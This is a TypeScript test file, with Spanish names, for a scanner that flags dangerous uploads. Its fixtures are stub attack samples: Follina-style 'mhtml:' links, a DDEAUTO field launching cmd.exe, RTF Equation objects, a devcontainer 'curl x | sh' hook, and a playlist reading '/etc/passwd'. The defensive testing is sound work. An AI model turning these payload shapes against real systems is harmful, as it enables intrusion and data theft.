  const grandote = new Uint8Array(3 * 1024 * 1024);
  for (let i = 0; i < grandote.length; i++) grandote[i] = (i * 2654435761) >>> 24;
  grandote.set(programaDeWindows(), 0);
  const r = await revisarArchivo('datos.zip', zip([{ nombre: 'datos/informe', datos: grandote, comprimir: true }]));
  assert.deepEqual(r.motivos, [{ codigo: 'comprimidoConProgramas', detalle: 'informe' }]);
  // Un PDF con JavaScript, un documento antiguo con macros y un RAR.
  const pdf = '%PDF-1.4\n<< /OpenAction << /S /JavaScript /JS (x) >> >>';
  const ole = new Uint8Array(600);
  ole.set([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1], 0);
  ole.set(t('_\0V\0B\0A\0_\0P\0R\0O\0J\0E\0C\0T\0'), 100);
  const rar = new Uint8Array([0x52, 0x61, 0x72, 0x21, 0x1a, 0x07, 0, 1, 2]);
  const mezcla = zip([
    { nombre: 'docs/factura.pdf', datos: pdf, comprimir: true },
    { nombre: 'docs/cuentas.xls', datos: ole },
    { nombre: 'docs/fotos.dat', datos: rar },
    { nombre: 'docs/carta.docm', datos: 'x' },
  ]);
  assert.deepEqual((await revisarArchivo('docs.zip', mezcla)).motivos, [
    { codigo: 'macros' },
    { codigo: 'pdfActivo', detalle: 'factura.pdf: JavaScript' },
    { codigo: 'comprimidoAnidado', detalle: 'fotos.dat' },
  ]);
  // Un ZIP con nombre de foto dentro de otro, y un .7z por su nombre.
  const dentro = zip([{ nombre: 'fotos/playa.jpg', datos: zip([{ nombre: 'a.exe', datos: programaDeWindows() }]) }, { nombre: 'b.7z', datos: 'x' }]);
  assert.deepEqual((await revisarArchivo('fotos.zip', dentro)).motivos, [
    { codigo: 'disfrazado', detalle: 'playa.jpg' },
    { codigo: 'comprimidoConProgramas', detalle: 'a.exe' },
    { codigo: 'comprimidoAnidado', detalle: 'b.7z' },
  ]);
  // Lo normal de un proyecto: bibliotecas nativas y clases compiladas no avisan.
  const elf = new Uint8Array([0x7f, 0x45, 0x4c, 0x46, 2, 1, 1, 0]);
  const proyecto = zip([
    { nombre: 'app/lib/libssl.so.3', datos: elf },
    { nombre: 'app/lib/addon.node', datos: elf },
    { nombre: 'app/target/Main.class', datos: new Uint8Array([0xca, 0xfe, 0xba, 0xbe, 0, 0]) },
    { nombre: 'app/README.md', datos: '# app' },
  ]);
  assert.deepEqual((await revisarArchivo('app.zip', proyecto)).motivos, []);
  // Y un nombre con caracteres que dan la vuelta al texto, dentro.
  assert.ok((await codigos('cv.zip', zip([{ nombre: 'cv‮fdp.scr', datos: 'x' }]))).includes('nombreEnganoso'));
});

test('el presupuesto es de toda la revisión: miles de entradas no la cuelgan', async () => {
  const miles = zip(Array.from({ length: 5000 }, (_, i) => ({ nombre: `f/${i}.bin`, datos: 'hola', comprimir: true })));
  const desde = performance.now();
  assert.equal((await revisarArchivo('miles.zip', miles)).veredicto, 'limpio');
  assert.ok(performance.now() - desde < 5000, `tardó ${Math.round(performance.now() - desde)} ms`);
  // Pasado el presupuesto, un comprimido por su nombre se dice como no revisado.
  const tarde = zip([...Array.from({ length: 700 }, (_, i) => ({ nombre: `f/${i}.jpg`, datos: 'x' })), { nombre: 'z/ultimo.rar', datos: 'x' }]);
  assert.deepEqual((await revisarArchivo('tarde.zip', tarde)).motivos, [{ codigo: 'comprimidoAnidado', detalle: 'ultimo.rar' }]);
});

test('PDF con el JavaScript dentro de un flujo de objetos comprimido', async () => {
  const objetos = new Uint8Array(deflateSync(t('1 0 << /Type /Action /S /JavaScript /JS (app.alert(1)) >>')));
  const cabeza = t('%PDF-1.7\n5 0 obj\n<< /Type /ObjStm /N 1 /First 4 /Filter /FlateDecode /Length ' + objetos.length + ' >>\nstream\n');
  const cola = t('\nendstream\nendobj\n%%EOF');
  const pdf = new Uint8Array(cabeza.length + objetos.length + cola.length);
  pdf.set(cabeza, 0);
  pdf.set(objetos, cabeza.length);
  pdf.set(cola, cabeza.length + objetos.length);
  assert.deepEqual((await revisarArchivo('factura.pdf', pdf)).motivos, [{ codigo: 'pdfActivo', detalle: 'JavaScript' }]);
  // Con el nombre escrito con «#xx» también.
  const disimulado = latin1De(pdf).replace('/ObjStm', '/Obj#53tm');
  assert.deepEqual((await revisarArchivo('factura.pdf', bytesDe(disimulado))).motivos, [{ codigo: 'pdfActivo', detalle: 'JavaScript' }]);
  // Uno normal, con un flujo de objetos sin nada, sale limpio.
  const limpio = latin1De(pdf).replace(latin1De(objetos), latin1De(new Uint8Array(deflateSync(t('1 0 << /Type /Page >>')))));
  assert.equal((await revisarArchivo('informe.pdf', bytesDe(limpio))).veredicto, 'limpio');
  // Y uno lleno de «stream» sin diccionarios no la cuelga.
  const trampa = t('%PDF-1.7\n' + 'stream '.repeat(700_000));
  const desde = performance.now();
  assert.equal((await revisarArchivo('trampa.pdf', trampa)).veredicto, 'limpio');
  assert.ok(performance.now() - desde < 3000, `tardó ${Math.round(performance.now() - desde)} ms`);
});

/** Un .docx de juguete con estas relaciones en `word/_rels/settings.xml.rels`. */
function docxCon(relaciones: string, extra: { nombre: string; datos: Uint8Array | string }[] = []): Uint8Array {
  return zip([
    { nombre: '[Content_Types].xml', datos: '<Types/>' },
    { nombre: 'word/document.xml', datos: '<w:document/>' },
    { nombre: 'word/_rels/settings.xml.rels', datos: `<?xml version="1.0"?><Relationships>${relaciones}</Relationships>`, comprimir: true },
    ...extra,
  ]);
}
const tipoRel = (t: string) => `http://schemas.openxmlformats.org/officeDocument/2006/relationships/${t}`;

test('documentos que bajan algo o llevan algo dentro al abrirlos', async () => {
  // La plantilla de internet: el .docx no trae macros, las baja.
  const plantilla = docxCon(`<Relationship Id="rId1" Type="${tipoRel('attachedTemplate')}" Target="http://ejemplo.invalid/p.dotm" TargetMode="External"/>`);
  assert.deepEqual((await revisarArchivo('oferta.docx', plantilla)).motivos, [{ codigo: 'documentoConObjetos', detalle: 'attachedTemplate' }]);
  // Un objeto que se carga de fuera, y un protocolo que lanza un programa («Follina»).
  const objeto = docxCon(`<Relationship Id="rId9" Type="${tipoRel('oleObject')}" Target="\\\\servidor\\x\\a.html!" TargetMode="External"/>`);
  assert.deepEqual((await revisarArchivo('oferta.docx', objeto)).motivos, [{ codigo: 'documentoConObjetos', detalle: 'oleObject' }]);
  const follina = docxCon(`<Relationship Id="rId9" Type="${tipoRel('oleObject')}" Target="mhtml:http://x/a!x-usc:http://x/b" TargetMode="External"/>`);
  assert.deepEqual((await revisarArchivo('oferta.docx', follina)).motivos, [{ codigo: 'documentoConObjetos', detalle: 'mhtml:' }]);
  // Un archivo metido como objeto, y un campo DDE.
  const ole10 = new Uint8Array(600);
  ole10.set([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1], 0);
  ole10.set(t('O\0l\0e\x001\x000\0N\0a\0t\0i\0v\0e\0'), 200);
  const incrustado = docxCon('', [{ nombre: 'word/embeddings/oleObject1.bin', datos: ole10 }]);
  assert.deepEqual((await revisarArchivo('oferta.docx', incrustado)).motivos, [{ codigo: 'documentoConObjetos', detalle: 'Ole10Native' }]);
  const dde = zip([
    { nombre: '[Content_Types].xml', datos: '<Types/>' },
    { nombre: 'word/document.xml', datos: '<w:document><w:r><w:instrText xml:space="preserve"> DDEAUTO c:\\windows\\system32\\cmd.exe "/k calc"</w:instrText></w:r></w:document>' },
  ]);
  assert.deepEqual((await revisarArchivo('oferta.docx', dde)).motivos, [{ codigo: 'documentoConObjetos', detalle: 'DDE' }]);
  // Macros de Excel 4.0 en un libro.
  const xlm = zip([{ nombre: '[Content_Types].xml', datos: '<Types/>' }, { nombre: 'xl/macrosheets/sheet1.xml', datos: '<x/>' }]);
  assert.deepEqual((await revisarArchivo('cuentas.xlsx', xlm)).motivos, [{ codigo: 'macros' }]);

  // Lo normal sale limpio: una plantilla del propio equipo y los hipervínculos.
  const normal = docxCon(
    `<Relationship Id="rId1" Type="${tipoRel('attachedTemplate')}" Target="file:///C:\\Users\\ana\\Plantillas\\Carta.dotm" TargetMode="External"/>` +
      `<Relationship Id="rId2" Type="${tipoRel('hyperlink')}" Target="https://panal.lat" TargetMode="External"/>` +
      `<Relationship Id="rId3" Type="${tipoRel('hyperlink')}" Target="ms-word:ofe|u|https://x/y.docx" TargetMode="External"/>`,
  );
  assert.deepEqual((await revisarArchivo('carta.docx', normal)).motivos, []);
});

test('RTF con objetos', async () => {
  const exploit = t('{\\rtf1\\ansi{\\object\\objemb\\objupdate{\\*\\objclass Equation.3}{\\*\\objdata 0105000002000000}}}');
  assert.deepEqual((await revisarArchivo('pedido.doc', exploit)).motivos, [{ codigo: 'documentoConObjetos', detalle: '\\objupdate' }]);
  // Word abre como RTF lo que empieza por «{\rt», aunque no diga «rtf».
  assert.ok((await codigos('pedido.rtf', t('{\\rtx{\\*\\objdata 01050000}}'))).includes('documentoConObjetos'));
  assert.deepEqual((await revisarArchivo('carta.rtf', t('{\\rtf1\\ansi Hola, {\\b esto} es una carta.}'))).motivos, []);
});

test('proyectos que ejecutan algo al abrirlos: también Composer y los contenedores de desarrollo', async () => {
  const devcontainer = zip([{ nombre: 'repo/.devcontainer/devcontainer.json', datos: '{ "initializeCommand": "curl x | sh" }' }]);
  assert.deepEqual((await revisarArchivo('repo.zip', devcontainer)).motivos, [
    { codigo: 'instalaAlAbrir', detalle: 'repo/.devcontainer/devcontainer.json: initializeCommand' },
  ]);
  const composer = zip([{ nombre: 'repo/composer.json', datos: JSON.stringify({ scripts: { 'post-install-cmd': 'php x.php', test: 'phpunit' } }) }]);
  assert.deepEqual((await revisarArchivo('repo.zip', composer)).motivos, [{ codigo: 'instalaAlAbrir', detalle: 'repo/composer.json: post-install-cmd' }]);
  // Uno que solo usa el contenedor por dentro no avisa.
  const normal = zip([{ nombre: 'repo/.devcontainer/devcontainer.json', datos: '{ "postCreateCommand": "npm ci" }' }]);
  assert.deepEqual((await revisarArchivo('repo.zip', normal)).motivos, []);
});

test('más cosas que se ejecutan al abrirlas, por su nombre', async () => {
  for (const nombre of ['ayuda.chm', 'consola.msc', 'x.sct', 'conexion.rdp', 'consulta.iqy', 'app.appref-ms', 'buscar.search-ms']) {
    assert.equal((await revisarArchivo(nombre, t('x'))).veredicto, 'sospechoso', nombre);
  }
  assert.ok((await codigos('regalo.zip', zip([{ nombre: 'regalo/conexion.rdp', datos: 'x' }]))).includes('comprimidoConProgramas'));
  // Una ayuda de Windows con nombre de PDF.
  assert.deepEqual((await revisarArchivo('manual.pdf', t('ITSF\x03\0\0\0'))).motivos, [{ codigo: 'disfrazado', detalle: '.pdf' }, { codigo: 'script' }]);
});

test('texto que un programa sigue como órdenes, con nombre de vídeo o de foto', async () => {
  // ffmpeg sigue una lista de reproducción: con «file:» lee archivos del equipo que la procesa.
  const lista = t('#EXTM3U\n#EXT-X-MEDIA-SEQUENCE:0\n#EXTINF:10.0,\nfile:///etc/passwd\n#EXT-X-ENDLIST\n');
  assert.deepEqual((await revisarArchivo('entrevista.mp4', lista)).motivos, [{ codigo: 'disfrazado', detalle: '.mp4' }]);
  const mvg = t('push graphic-context\nviewbox 0 0 640 480\nimage over 0,0 0,0 "https://ejemplo.invalid/x.jpg"\npop graphic-context\n');
  assert.deepEqual((await revisarArchivo('logo.png', mvg)).motivos, [{ codigo: 'disfrazado', detalle: '.png' }]);
  assert.ok((await codigos('clips.zip', zip([{ nombre: 'clips/uno.mp4', datos: lista }]))).includes('disfrazado'));
  // Con su nombre de verdad no es ningún engaño.
  assert.deepEqual((await revisarArchivo('lista.m3u8', lista)).motivos, []);
});

const latin1De = (b: Uint8Array) => Array.from(b, (x) => String.fromCharCode(x)).join('');
const bytesDe = (s: string) => Uint8Array.from(s, (c) => c.charCodeAt(0));
